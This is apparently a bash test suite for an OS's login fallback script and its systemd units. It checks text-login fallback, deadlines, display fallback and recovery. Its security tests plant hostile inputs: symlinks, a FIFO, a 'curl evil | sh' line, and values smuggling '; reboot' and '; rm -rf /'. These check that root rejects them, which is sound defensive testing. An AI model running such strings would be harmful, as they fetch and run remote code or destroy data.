#!/usr/bin/env bash
# shellcheck disable=SC2016  # literal $ in the stand-ins and unit lines
# The login's safety net (ADR 0050): system/usr/share/simurvan/bin/login-fallback
# with stand-ins for systemctl, loginctl and the journal, and the units that
# run it (simurvan-text-login.service, simurvan-login-watch.service, greetd's
# drop-in). Whatever stops the login screen, tty1 ends at a text login that
# says why and how to report it, in a bounded time, and never takes tty1
# from a person who is logged in. The ISO E2E (tests/e2e/gpu-guest.sh, case
# login-fallback) runs the same on a VM with greetd broken, then a greeter
# that hangs.
set -uo pipefail

ROOT=$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")/.." && pwd)
LF=$ROOT/system/usr/share/simurvan/bin/login-fallback
U=$ROOT/system/usr/lib/systemd/system
TEXT=$U/simurvan-text-login.service
WATCH=$U/simurvan-login-watch.service
DROPIN=$U/greetd.service.d/simurvan.conf
GREETER=$ROOT/system/usr/share/simurvan/bin/greeter
DOCTOR=$ROOT/crates/simurvan-doctor/src/graphics.rs
PASS=0 FAIL=0
check() { # check <name> <cmd...>
    local name=$1
    shift
    if "$@"; then PASS=$((PASS + 1)); else FAIL=$((FAIL + 1)); printf 'FAIL %s\n' "$name"; fi
}

work=$(mktemp -d)
trap '[[ -n ${KEEP:-} ]] || rm -rf -- "$work"' EXIT
bin=$work/bin
mkdir -p "$bin"
# systemctl: greetd's state from GREETD (active), its Result from RESULT;
# every call kept.
cat >"$bin/systemctl" <<'S'
#!/usr/bin/env bash
echo "$*" >>"$WORK/systemctl"
case $* in
    "is-active --quiet greetd.service") [[ ${GREETD:-active} == active ]] ;;
    "show greetd.service -p Result --value") echo "${RESULT:-start-limit-hit}" ;;
    *) exit 0 ;;
esac
S
# loginctl: the sessions in SESSIONS ("ID:CLASS ...").
cat >"$bin/loginctl" <<'S'
#!/usr/bin/env bash
case $1 in
    list-sessions) for s in ${SESSIONS:-}; do echo "${s%%:*} 1000 someone seat0 tty1"; done ;;
    show-session) for s in ${SESSIONS:-}; do [[ ${s%%:*} == "$2" ]] && echo "${s#*:}"; done ;;
esac
S
cat >"$bin/journal" <<'S'
#!/usr/bin/env bash
tag= prio=
while (($#)); do
    case $1 in -t) tag=$2; shift 2 ;; -p) prio=$2; shift 2 ;; *) shift ;; esac
done
while IFS= read -r l; do echo "$tag/$prio: $l" >>"$WORK/journal"; done
S
printf '#!/bin/sh\necho "virtio-pci 0x1af4:0x1050"\n' >"$bin/client-env"
# simurvan (ADR 0052): display-fallback ends with DF_RC (0) and says so;
# state's display fact is DISPLAY (reboot), in simurvan state's columns.
cat >"$bin/simurvan" <<'S'
#!/usr/bin/env bash
echo "$*" >>"$WORK/simurvan"
case $1 in
    machine)
        # BUSY_CALLS: its first calls find another update holding the lock,
        # in simurvan update's own words (crates/simurvan-system/src/update.rs).
        echo x >>"$WORK/df-calls"
        if (($(wc -l <"$WORK/df-calls") <= ${BUSY_CALLS:-0})); then
            echo 'error: another `simurvan update` is running' >&2
            exit 1
        fi
        echo "${DF_SAYS:-display fallback: as asked ($4)}"; exit "${DF_RC:-0}" ;;
    state) printf '%-10s %s\n' cmdline holds display "${DISPLAY_FACT:-reboot: nomodeset after the next boot}" ;;
esac
S
chmod +x "$bin"/*
# A machine with a display (card0) unless a test takes it away.
mkdir -p "$work/sys/class/drm/card0/device"

L() { # L [VAR=value...] ARGS...: login-fallback with the stand-ins
    local vars=()
    while [[ ${1:-} == *=* ]]; do vars+=("$1"); shift; done
    env -i PATH="$bin:/usr/bin:/bin" WORK="$work" SIMURVAN_LOGIN_RUN="$work/run" SIMURVAN_LOGIN_OWN="$work/own" SIMURVAN_JOURNAL=journal \
        SIMURVAN_CLIENT_ENV_CMD="$bin/client-env" SIMURVAN_SYS="$work/sys" SIMURVAN_CMD="$bin/simurvan" \
        SIMURVAN_E2E_DIR="$work/e2e" SIMURVAN_DISPLAY_SETTLE=1 SIMURVAN_DISPLAY_RETRY_WAIT=0 "${vars[@]}" bash "$LF" "$@"
}
fresh() { rm -rf -- "$work/run" "$work/own" "$work/systemctl" "$work/journal" "$work/simurvan" "$work/df-calls"; }

# ---- the note: what a text login shows above its prompt
n=$(L note "nothing was drawn")
check "the note says what happened" grep -q '^Simurvan could not start its graphical login on this screen' <<<"$n"
check "why, with the GPU" grep -qxF 'Why: nothing was drawn (GPU: virtio-pci 0x1af4:0x1050)' <<<"$n"
check "how to report it, in one line" grep -qxF 'Report it: log in, run simurvan doctor, send to github.com/simurlabs/os/issues' <<<"$n"
check "the address is doctor's" grep -qF 'const REPORT_URL: &str = "https://github.com/simurlabs/os/issues";' "$DOCTOR"
fits() { ! grep -v '^Why: ' <<<"$n" | grep -q '.\{81\}'; }
check "every line but the reason fits 80 columns (an old machine's console)" fits
check "no backslash, which agetty's issue file would expand" bash -c '! grep -qF "\\" <<<"$1"' _ "$n"
check "no reason: usage, exit 2" bash -c '"$@" >/dev/null 2>&1; test $? -eq 2' _ env -i PATH=/usr/bin:/bin bash "$LF"

# ---- the record: this boot's login, for the watch and doctor
fresh
L record graphical
check "a graphical login is recorded with the GPU" test "$(cat "$work/run/state")" = $'login\tgraphical\ngpu\tvirtio-pci 0x1af4:0x1050'
L record text "Hyprland exited with 134"
check "a text login with its reason" test "$(cat "$work/run/state")" = $'login\ttext\nreason\tHyprland exited with 134\ngpu\tvirtio-pci 0x1af4:0x1050'
check "never half a file: no temporary left" test ! -e "$work/run/.state.tmp"
mkdir -p "$work/ro" && chmod 555 "$work/ro"
check "a directory it cannot write: it says so by its exit, nothing else" \
    bash -c '! env -i PATH=/usr/bin:/bin SIMURVAN_LOGIN_RUN="$1/ro/run" SIMURVAN_CLIENT_ENV_CMD=true bash "$2" record graphical 2>/dev/null' _ "$work" "$LF"
chmod 755 "$work/ro"

# ---- the watch: the login screen within its deadline, or the text login
fresh
mkdir -p "$work/run" && printf 'login\tgraphical\n' >"$work/run/state"
t0=$SECONDS
L SIMURVAN_LOGIN_DEADLINE=5 watch
check "a login on the screen: the watch ends at once" test $((SECONDS - t0)) -le 1
check "and starts nothing" bash -c '! grep -q "^start" "$1/systemctl" 2>/dev/null' _ "$work"
check "0076: it lets the boot screen's frame go, without waiting on it" test "$(cat "$work/systemctl")" = 'stop --no-block simurvan-splash-hold.service'

fresh
t0=$SECONDS
L SIMURVAN_LOGIN_DEADLINE=2 watch
check "nothing by the deadline: it waits the deadline, no more ($((SECONDS - t0)) s)" test $((SECONDS - t0)) -ge 2 -a $((SECONDS - t0)) -le 4
check "then the text login takes tty1, without waiting on it" grep -qx 'start --no-block simurvan-text-login.service' "$work/systemctl"
check "with its reason for the screen" test "$(cat "$work/own/reason")" = "the login screen did not come up within 2 s"
check "and the journal says so, naming the GPU" grep -qx 'simurvan-login/warning: the login screen did not come up within 2 s (GPU: virtio-pci 0x1af4:0x1050); the text login takes tty1' "$work/journal"

fresh
(sleep 1 && mkdir -p "$work/run" && printf 'login\ttext\n' >"$work/run/state") &
L SIMURVAN_LOGIN_DEADLINE=4 watch
wait
check "the greeter's own text login counts as a login" bash -c '! grep -q simurvan-text-login "$1/systemctl" 2>/dev/null' _ "$work"

fresh
L SIMURVAN_LOGIN_DEADLINE=1 GREETD=failed watch
check "greetd gone (failed: its OnFailure= is the text login): nothing started" bash -c '! grep -q "^start" "$1/systemctl"' _ "$work"
fresh
L SIMURVAN_LOGIN_DEADLINE=1 SESSIONS="c1:greeter 3:user" watch
check "someone logged in: tty1 is never taken from them" bash -c '! grep -q "^start" "$1/systemctl"' _ "$work"
check "... and it says so" grep -q 'someone is logged in: tty1 is left alone' "$work/journal"
fresh
L SIMURVAN_LOGIN_DEADLINE=1 SESSIONS="c1:greeter" watch
check "only the greeter's session: the text login" grep -qx 'start --no-block simurvan-text-login.service' "$work/systemctl"

# SH-M2: greetd started again in the same boot (a crash under Restart=, a
# `systemctl restart greetd`) pulls the watch in again; the first greeter's
# record must not stand for the new greeter, or a new greeter that hangs is
# never replaced. greetd's own ExecStartPre= lines for the record's
# directory run here as its drop-in writes them, on the test's paths
# (install -d -o greeter needs root: the directory is simply made).
greetd_starts() {
    local line cmd=()
    while IFS= read -r line; do
        line=${line#ExecStartPre=}
        line=${line#-}
        [[ $line == */run/simurvan/login* ]] || continue
        read -ra cmd <<<"${line//\/run\/simurvan\/login/$work/run}"
        if [[ ${cmd[0]} == /usr/bin/install ]]; then mkdir -p -- "${cmd[-1]}"; else "${cmd[@]}"; fi
    done < <(grep '^ExecStartPre=' "$DROPIN")
}
fresh
mkdir -p "$work/run" && printf 'login\tgraphical\ngpu\tvirtio-pci 0x1af4:0x1050\n' >"$work/run/state"
greetd_starts
L SIMURVAN_LOGIN_DEADLINE=1 watch
check "SH-M2: greetd started again: the earlier greeter's record does not count" grep -qx 'start --no-block simurvan-text-login.service' "$work/systemctl"
fresh
greetd_starts
(sleep 1 && L record graphical) &
L SIMURVAN_LOGIN_DEADLINE=4 watch
wait
check "SH-M2: ... the new greeter's own record still does" bash -c '! grep -q simurvan-text-login "$1/systemctl" 2>/dev/null' _ "$work"

# Audit (root boundaries): greetd restarted while the watch still waits.
# The units as systemd runs them: greetd's start runs its ExecStartPre=
# lines (the earlier record cleared) and wants the watch, which systemd
# finds running; a restart reaches the watch only when it is PartOf=
# greetd (systemd.unit(5): a restart of greetd is propagated to it). Its
# deadline must then be the new start's: the earlier one's ran out first.
# A deadline of 8 s, greetd restarted 4 s in: the watch counts whole seconds
# (bash's SECONDS), so a deadline of N s ends between N-1 and N+1 s after
# its start; the first start's then ends by 9.2 s at the latest, the
# second's at 11 s at the earliest, and the check is between them.
watch_bg() { L SIMURVAN_LOGIN_DEADLINE=8 watch 2>/dev/null & watch_pid=$!; }
# systemd stops the watch's whole cgroup; here, every process under the
# background job, deepest first (`env` may run bash as its child rather
# than become it, as some coreutils builds do).
stop_tree() {
    local c
    for c in $(pgrep -P "$1"); do stop_tree "$c"; done
    kill -TERM "$1" 2>/dev/null
}
restart_greetd() {
    if grep -qx 'PartOf=greetd.service' "$WATCH"; then
        stop_tree "$watch_pid"
        wait "$watch_pid" 2>/dev/null
    fi
    greetd_starts
    if grep -qx 'PartOf=greetd.service' "$WATCH"; then watch_bg; fi
}
fresh
greetd_starts
watch_bg
sleep 4
restart_greetd
sleep 6.2
check "greetd restarted 4 s before the deadline: the new greeter still has its whole deadline" \
    bash -c '! grep -q simurvan-text-login "$1/systemctl" 2>/dev/null' _ "$work"
L record graphical
wait
check "... and its login stands the watch down" bash -c '! grep -q simurvan-text-login "$1/systemctl" 2>/dev/null' _ "$work"

# ---- issue: the text login service's screen
fresh
mkdir -p "$work/own" && echo "the login screen did not come up within 90 s" >"$work/own/reason"
L issue
check "the watch's reason goes on the screen" grep -qxF 'Why: the login screen did not come up within 90 s (GPU: virtio-pci 0x1af4:0x1050)' "$work/own/text-login.issue"
check "and in the record, for doctor" grep -qx $'reason\tthe login screen did not come up within 90 s' "$work/own/state"
check "recorded as a text login" grep -qx $'login\ttext' "$work/own/state"
fresh
L RESULT=start-limit-hit issue
check "greetd failed: its own result is the reason" grep -qxF 'Why: the login service (greetd) stopped: start-limit-hit (GPU: virtio-pci 0x1af4:0x1050)' "$work/own/text-login.issue"
check "... and the journal says so" grep -q '^simurvan-login/warning: text login on tty1: the login service (greetd) stopped: start-limit-hit' "$work/journal"

# ---- ADR 0052: the display causes and the display fallback
fresh
L note "Hyprland exited with 134" gles-below-3 >"$work/n"
check "no OpenGL ES 3.0: the note says what the next start does" grep -qxF "start the screen's basic mode is used, drawn by the CPU: restart for it." "$work/n"
L note "x" no-display >>"$work/n"
check "no picture: so does its note" grep -qxF "The GPU's driver left no picture on this screen. From the next start the" "$work/n"
check "every line of them fits 80 columns, no backslash" bash -c '! grep -v "^Why: " "$1" | grep -q ".\{81\}" && ! grep -qF "\\" "$1"' _ "$work/n"
check "a display: no cause" test -z "$(L cause)"
printf 'x\n[CRITICAL] EGL: failed to create a context with either GLES3.2 or 3.0\n' >"$work/hl.log"
check "Hyprland's GLES 3 line: gles-below-3" test "$(L cause /nonexistent "$work/hl.log")" = gles-below-3
check "the line is Hyprland's own (0.57.2 src/render/OpenGL.cpp)" grep -qF "GLES_LINE='failed to create a context with either GLES3'" "$LF"
mv "$work/sys/class/drm/card0" "$work/card0.off"
# fbcon, the console's own device, is always there (ISO E2E run
# 47585379790: counted as a framebuffer, the cause was missed).
mkdir -p "$work/sys/class/graphics/fbcon"
check "no DRM card, no framebuffer (fbcon is not one): no-display" test "$(L cause "$work/hl.log")" = no-display
mkdir -p "$work/sys/class/graphics/fb0"
check "a framebuffer (the console shows): no cause" test -z "$(L cause)"
rm -rf -- "$work/sys/class/graphics"
L record text "no display device (no DRM card) after 15 s" no-display
check "the record keeps the cause" test "$(cat "$work/run/state")" = $'login\ttext\nreason\tno display device (no DRM card) after 15 s\ncause\tno-display\ngpu\tvirtio-pci 0x1af4:0x1050'

# The watch: a text login with a display cause asks for the fallback once.
L SIMURVAN_LOGIN_DEADLINE=3 watch
check "the watch asks for the display fallback, without waiting on it" grep -qx 'start --no-block simurvan-display-fallback.service' "$work/systemctl"
check "with the cause, for the unit" test "$(cat "$work/own/display-asked")" = no-display
L SIMURVAN_LOGIN_DEADLINE=3 watch
check "once a boot" test "$(grep -c display-fallback "$work/systemctl")" = 1
fresh
mkdir -p "$work/run" && printf 'login\ttext\nreason\tHyprland exited with 3\n' >"$work/run/state"
L SIMURVAN_LOGIN_DEADLINE=3 watch
check "a text login with no display cause: no fallback" bash -c '! grep -q "^start" "$1/systemctl" 2>/dev/null' _ "$work"
check "0076: a text login lets the boot screen's frame go too" grep -qx 'stop --no-block simurvan-splash-hold.service' "$work/systemctl"
fresh
L issue
check "the text login service: no picture is a display cause too" grep -qx 'start --no-block simurvan-display-fallback.service' "$work/systemctl"
check "... and its screen says what the next start does" grep -qF "From the next start the" "$work/own/text-login.issue"

# The unit: no picture, nobody logged in: set, then restart into it.
L display
check "display: simurvan machine display-fallback with the cause" grep -qx 'machine display-fallback --cause no-display' "$work/simurvan"
check "its words go to the journal" grep -q 'simurvan-login/info: display fallback: as asked (no-display)' "$work/journal"
check "no picture, nobody logged in, on the next boot: it restarts" grep -qx reboot "$work/systemctl"
rm -f "$work/systemctl" "$work/simurvan"
L SESSIONS="5:user" display
check "someone logged in (over the network): set, no restart" bash -c '! grep -q reboot "$1/systemctl" 2>/dev/null' _ "$work"
rm -f "$work/systemctl"
L DISPLAY_FACT="holds" display
check "the fallback not on the next boot after all: no restart" bash -c '! grep -q reboot "$1/systemctl" 2>/dev/null' _ "$work"
rm -f "$work/systemctl" "$work/simurvan"
L DF_RC=1 display
check "the fallback refused: no restart" bash -c '! grep -q reboot "$1/systemctl" 2>/dev/null' _ "$work"
check "... and the journal says so" grep -q 'the display fallback was not set (exit 1)' "$work/journal"
check "an update's failure is tried three times in all" test "$(grep -c display-fallback "$work/simurvan")" = 3
rm -f "$work/simurvan"
L DF_RC=1 DF_SAYS="display fallback: not for this boot: x" display
check "the machine's refusal is not tried again" test "$(grep -c display-fallback "$work/simurvan")" = 1
# SH-M3: another update holding the lock (simurvan-hardware-later
# installing a driver at the same boot, apps-online installing Chromium)
# is waited for, not counted as one of the three tries: a driver's
# download takes minutes, the three tries 40 s.
rm -f "$work/systemctl" "$work/simurvan" "$work/df-calls"
L BUSY_CALLS=5 display
check "SH-M3: the lock held by another update is waited for, past three tries" test "$(grep -c display-fallback "$work/simurvan")" = 6
check "SH-M3: ... then the fallback is set and the machine restarts into it" grep -qx reboot "$work/systemctl"
check "SH-M3: ... and the journal says it waited, once" test "$(grep -c 'another update holds the lock' "$work/journal")" = 1
rm -f "$work/systemctl" "$work/simurvan" "$work/df-calls"
t0=$SECONDS
L BUSY_CALLS=1000000 SIMURVAN_DISPLAY_LOCK_WAIT=2 SIMURVAN_DISPLAY_RETRY_WAIT=0.2 display
check "SH-M3: the wait for the lock is bounded ($((SECONDS - t0)) s)" test $((SECONDS - t0)) -le 4
check "SH-M3: ... and a lock never freed sets nothing, no restart" bash -c 'grep -q "the display fallback was not set" "$1/journal" && ! grep -q reboot "$1/systemctl" 2>/dev/null' _ "$work"
check "SH-M3: the bound fits inside the unit's own start timeout" bash -c 'w=$(grep -oP "LOCK_WAIT=\\$\\{SIMURVAN_DISPLAY_LOCK_WAIT:-\\K[0-9]+" "$1"); t=$(grep -oP "^TimeoutStartSec=\\K[0-9]+" "$2"); [[ -n $w && -n $t ]] && ((w + 120 <= t))' _ "$LF" "$U/simurvan-display-fallback.service"
# ADR 0368: the line may go on with the holder's process; the scripts
# match the words, not the whole line.
check "SH-M3: the lock's words are simurvan update's own" grep -qF '"another `simurvan update` is running' "$ROOT/crates/simurvan-system/src/update.rs"
rm -f "$work/systemctl" "$work/simurvan"
mkdir -p "$work/e2e" && : >"$work/e2e/hold-reboot"
(sleep 2; rm -f "$work/e2e/hold-reboot") &
t0=$SECONDS
L display
wait
check "the E2E's hold: the restart waits for it ($((SECONDS - t0)) s)" test $((SECONDS - t0)) -ge 2 -a "$(grep -c reboot "$work/systemctl")" = 1
# A driver that binds late: the display comes during the settle time.
rm -f "$work/systemctl" "$work/simurvan"
(sleep 0.5; mv "$work/card0.off" "$work/sys/class/drm/card0") &
L SIMURVAN_DISPLAY_SETTLE=3 display
wait
check "a late display: nothing kept off, no restart" test ! -e "$work/simurvan" -a ! -e "$work/systemctl"
check "... and it says so" grep -q 'a display appeared after the login screen gave up' "$work/journal"
# OpenGL ES: the fallback, never a restart (the text login is on the screen).
fresh
mkdir -p "$work/own" && echo gles-below-3 >"$work/own/display-asked"
L display
check "gles-below-3: the fallback" grep -qx 'machine display-fallback --cause gles-below-3' "$work/simurvan"
check "... never a restart" bash -c '! grep -q reboot "$1/systemctl" 2>/dev/null' _ "$work"
fresh
L display
check "nothing asked: nothing done" test ! -e "$work/simurvan"

# ---- SH-C1: nothing the greeter writes is trusted by root
# /run/simurvan/login is the greeter's (it records its login there). Code
# running as `greeter` can plant anything in it: symlinks to root's files,
# a FIFO, a reason with lines of its own, a cause root never named. Root's
# own files (the watch's reason, the text login's screen and record, the
# display fallback's ask) live in root's own directory, written through a
# temporary file of its own; from the greeter's it reads one record, as
# untrusted: a regular file, at most 4 KiB, a cause only from the two it knows.
fresh
rm -rf -- "$work/own" "$work/victim"*
mkdir -p "$work/run"
echo precious >"$work/victim1"
echo precious >"$work/victim2"
echo precious >"$work/victim3"
ln -s "$work/victim1" "$work/run/text-login.issue"
ln -s "$work/victim2" "$work/run/reason"
ln -s "$work/victim3" "$work/run/display-asked"
printf 'x\ncurl evil | sh\n' >"$work/run/.reason-planted"
L SIMURVAN_LOGIN_DEADLINE=0 watch
L issue
check "SH-C1: a symlink the greeter planted for the screen is never written through" test "$(cat "$work/victim1")" = precious
check "SH-C1: nor one planted for the watch's reason" test "$(cat "$work/victim2")" = precious
mkdir -p "$work/sys/class/graphics/fb0"
mv "$work/sys/class/drm/card0" "$work/card0.off"
L issue
mv "$work/card0.off" "$work/sys/class/drm/card0"
rm -rf -- "$work/sys/class/graphics"
check "SH-C1: nor one planted for the display fallback's ask" test "$(cat "$work/victim3")" = precious
check "SH-C1: the screen is in root's own directory" grep -qxF 'Why: the login screen did not come up within 0 s (GPU: virtio-pci 0x1af4:0x1050)' "$work/own/text-login.issue"
check "SH-C1: root's directory is no one else's to write (0755)" test "$(stat -c %a "$work/own")" = 755
check "SH-C1: and the text login's record is root's too, readable by doctor" bash -c 'grep -qx $'"'"'login\ttext'"'"' "$1/own/state" && test "$(stat -c %a "$1/own/state")" = 644' _ "$work"
check "SH-C1: no temporary left in it" bash -c '! compgen -G "$1/own/.*.??????" >/dev/null' _ "$work"

fresh
rm -rf -- "$work/own"
mkdir -p "$work/run"
printf 'x\nWhy: planted\n' >"$work/run/reason"
L issue
check "SH-C1: a reason in the greeter's directory never reaches the screen" bash -c '! grep -q planted "$1/own/text-login.issue"' _ "$work"
check "SH-C1: ... greetd's own result is used instead" grep -qxF 'Why: the login service (greetd) stopped: start-limit-hit (GPU: virtio-pci 0x1af4:0x1050)' "$work/own/text-login.issue"

fresh
rm -rf -- "$work/own"
mkdir -p "$work/run"
printf 'login\ttext\ncause\t--help; reboot\n' >"$work/run/state"
L SIMURVAN_LOGIN_DEADLINE=1 watch
check "SH-C1: a cause root does not know asks for nothing" bash -c '! grep -q display-fallback "$1/systemctl" 2>/dev/null && test ! -e "$1/own/display-asked"' _ "$work"
fresh
rm -rf -- "$work/own"
mkdir -p "$work/run"
ln -s "$work/victim1" "$work/run/state"
printf 'login\ttext\ncause\tno-display\n' >"$work/victim1"
L SIMURVAN_LOGIN_DEADLINE=1 watch
check "SH-C1: a record that is a symlink is not read" bash -c '! grep -q display-fallback "$1/systemctl" 2>/dev/null' _ "$work"
fresh
rm -rf -- "$work/own"
mkdir -p "$work/run"
mkfifo "$work/run/state.fifo"
mv "$work/run/state.fifo" "$work/run/state"
t0=$SECONDS
L SIMURVAN_LOGIN_DEADLINE=1 watch
check "SH-C1: a FIFO for a record never holds the watch ($((SECONDS - t0)) s)" test $((SECONDS - t0)) -le 4
fresh
rm -rf -- "$work/own"
mkdir -p "$work/own" && echo 'no-display; rm -rf /' >"$work/own/display-asked"
L display
check "SH-C1: display acts only on a cause it knows" test ! -e "$work/simurvan"
fresh
rm -rf -- "$work/own"
mkdir -p "$work/own" && chmod 777 "$work/own"
L issue
check "SH-C1: a root directory others can write is refused, never written" test ! -e "$work/own/text-login.issue"
check "SH-C1: ... and the journal says so" grep -q "is not root's own" "$work/journal"
chmod 755 "$work/own"
rm -rf -- "$work/own"
mkdir -p "$work/elsewhere"
ln -s "$work/elsewhere" "$work/own"
L issue
check "SH-C1: a symlink in place of root's directory is refused" test ! -e "$work/elsewhere/text-login.issue"
rm -f -- "$work/own"
fresh
rm -rf -- "$work/own"
L record text "Hyprland exited with 134" gles-below-3
check "SH-C1: the greeter still records in its own directory" grep -qx $'cause\tgles-below-3' "$work/run/state"
L SIMURVAN_LOGIN_DEADLINE=1 watch
check "SH-C1: and its known cause still asks for the fallback, in root's directory" test "$(cat "$work/own/display-asked")" = gles-below-3

# ---- the units, as systemd reads them
key() { grep -qxF -- "$2" "$1"; }
check "the text login stops greetd (and any getty on tty1)" key "$TEXT" 'Conflicts=greetd.service getty@tty1.service'
check "it writes its screen first, never failing for it" key "$TEXT" 'ExecStartPre=-/usr/share/simurvan/bin/login-fallback issue'
issue_path=$(grep -oP '^ExecStart=-/sbin/agetty --issue-file \K\S+' "$TEXT")
check "agetty shows the file login-fallback writes" test "$issue_path" = /run/simurvan/login-root/text-login.issue
check "... which is where issue writes it" grep -qF '{ note "$reason" "$c" || true; } | put text-login.issue' "$LF"
check "and login-fallback's own directory is that one (root's, not the greeter's)" grep -qF 'OWN=${SIMURVAN_LOGIN_OWN:-/run/simurvan/login-root}' "$LF"
check "the greeter's directory is still the greeter's record's" grep -qF 'RUN=${SIMURVAN_LOGIN_RUN:-/run/simurvan/login}' "$LF"
check "doctor reads root's record first, then the greeter's" bash -c 'grep -qF "\"/run/simurvan/login-root/state\"" "$1" && grep -qF "\"/run/simurvan/login/state\"" "$1"' _ "$DOCTOR"
check "on tty1" key "$TEXT" 'TTYPath=/dev/tty1'
# ADR 0049: the boot screen and greetd leave tty1 in graphics mode, where
# the console draws nothing. systemd's TTYReset= sets text mode
# (terminal_reset_ioctl: KDSETMODE KD_TEXT).
check "in text mode (TTYReset=), cleared, from a clean VT" bash -c 'grep -qx TTYReset=yes "$1" && grep -qx TTYVHangup=yes "$1" && grep -qx TTYVTDisallocate=yes "$1"' _ "$TEXT"
check "a login after every logout" key "$TEXT" 'Restart=always'
check "the watch waits without holding up the boot (Type=exec)" key "$WATCH" 'Type=exec'
check "the watch runs login-fallback watch" key "$WATCH" 'ExecStart=/usr/share/simurvan/bin/login-fallback watch'
check "the watch comes after greetd" key "$WATCH" 'After=greetd.service'
check "the watch stops and restarts with greetd (PartOf=)" key "$WATCH" 'PartOf=greetd.service'
check "greetd's failure starts the text login" key "$DROPIN" 'OnFailure=simurvan-text-login.service'
check "greetd's own restarts don't fire OnFailure= (only giving up does)" key "$DROPIN" 'RestartMode=direct'
check "greetd brings the watch" key "$DROPIN" 'Wants=simurvan-login-watch.service'
check "greetd makes the record's directory, the greeter's" key "$DROPIN" 'ExecStartPre=-/usr/bin/install -d -o greeter -g greeter -m 0755 /run/simurvan/login'
check "the watch's deadline is the 90 s its unit and ADR 0050 say" bash -c 'grep -qF "DEADLINE=\${SIMURVAN_LOGIN_DEADLINE:-90}" "$1" && grep -q "within 90 s" "$2"' _ "$LF" "$WATCH"
# The greeter's own wait (20 s), plus stopping a Hyprland (5 s, then 5 s
# after SIGKILL), plus a retry's start, stay well inside the deadline.
# ADR 0052: and the wait for a late display device (15 s) before it.
gw=$(grep -oP '\bWAIT=\$\{SIMURVAN_GREETER_WAIT:-\K[0-9]+' "$GREETER")
cw=$(grep -oP 'CARD_WAIT=\$\{SIMURVAN_GREETER_CARD_WAIT:-\K[0-9]+' "$GREETER")
check "the greeter's card wait ($cw s) and watchdog ($gw s) end well inside the deadline" test $((cw + gw + 10 + 30)) -le 90
check "the greeter records its logins through login-fallback" bash -c 'grep -q "record graphical" "$1" && grep -q "record text" "$1"' _ "$GREETER"

DF=$U/simurvan-display-fallback.service
check "the fallback unit runs login-fallback display" key "$DF" 'ExecStart=/usr/share/simurvan/bin/login-fallback display'
check "once, as a oneshot started on its own (no [Install])" bash -c 'grep -qx Type=oneshot "$1" && ! grep -q "^\[Install\]" "$1"' _ "$DF"

# ---- a recovery that failed (ADR 0009): the login screen held for this
# boot, the text login says what happened and how to repair it
fresh
L recovery >/dev/null 2>&1
check "by hand, without systemd's SERVICE_RESULT: usage, exit 2" test $? -eq 2
L SERVICE_RESULT=success recovery
check "a recovery that succeeded holds nothing" test ! -e "$work/own/recovery-failed"
check "and starts nothing" bash -c '! grep -q "^start" "$1/systemctl" 2>/dev/null' _ "$work"
L SERVICE_RESULT=timeout recovery
check "one that timed out is marked" grep -qF '(timeout)' "$work/own/recovery-failed"
L SERVICE_RESULT=exit-code EXIT_STATUS=1 recovery
check "one that failed is marked, with its exit" grep -qF 'did not finish (exit-code, exit 1)' "$work/own/recovery-failed"
check "the text login takes tty1" grep -qx 'start --no-block simurvan-text-login.service' "$work/systemctl"
check "the boot screen's frame is let go" grep -qx 'stop --no-block simurvan-splash-hold.service' "$work/systemctl"
L issue
n=$(cat "$work/own/text-login.issue")
check "the text login says an update or rollback was cut off" grep -q '^An update or a rollback was cut off' <<<"$n"
check "and how to repair it" grep -qxF '  sudo simurvan update --recover' <<<"$n"
check "why: the recovery's own result" grep -qxF 'Why: the recovery of an update or rollback that was cut off did not finish (exit-code, exit 1) (GPU: virtio-pci 0x1af4:0x1050)' <<<"$n"
check "the way to the desktop anyway names the mark" grep -qxF "  sudo rm $work/own/recovery-failed" <<<"$n"
check "not the graphical login's words" bash -c '! grep -q "could not start its graphical login" <<<"$1"' _ "$n"
check "every line but the reason fits 80 columns" fits
check "no backslash" bash -c '! grep -qF "\\" <<<"$1"' _ "$n"
check "recorded as a text login for the recovery" grep -qxP 'cause\trecovery' "$work/own/state"
check "no display fallback is asked for" test ! -e "$work/own/display-asked"
L SERVICE_RESULT=success recovery
check "a later recovery that succeeds lets the login screen start" test ! -e "$work/own/recovery-failed"
REC=$U/simurvan-update-recover.service
check "the recovery's unit runs it however the recovery ends" key "$REC" 'ExecStopPost=-/usr/share/simurvan/bin/login-fallback recovery'
check "greetd comes after the recovery" grep -q '^After=.*simurvan-update-recover.service' "$DROPIN"
check "and does not start while the mark is there" key "$DROPIN" 'ConditionPathExists=!/run/simurvan/login-root/recovery-failed'
check "the mark is where login-fallback writes it" bash -c 'grep -qF "OWN=\${SIMURVAN_LOGIN_OWN:-/run/simurvan/login-root}" "$1" && grep -qx "RECOVERY_MARK=recovery-failed" "$1"' _ "$LF"
check "the text login waits for the recovery too (systemd-user-sessions)" bash -c 'grep -q "^After=.*systemd-user-sessions.service" "$1" && grep -q "^Before=.*systemd-user-sessions.service" "$2"' _ "$TEXT" "$REC"

echo "login fallback: $PASS passed, $FAIL failed"
((FAIL == 0))
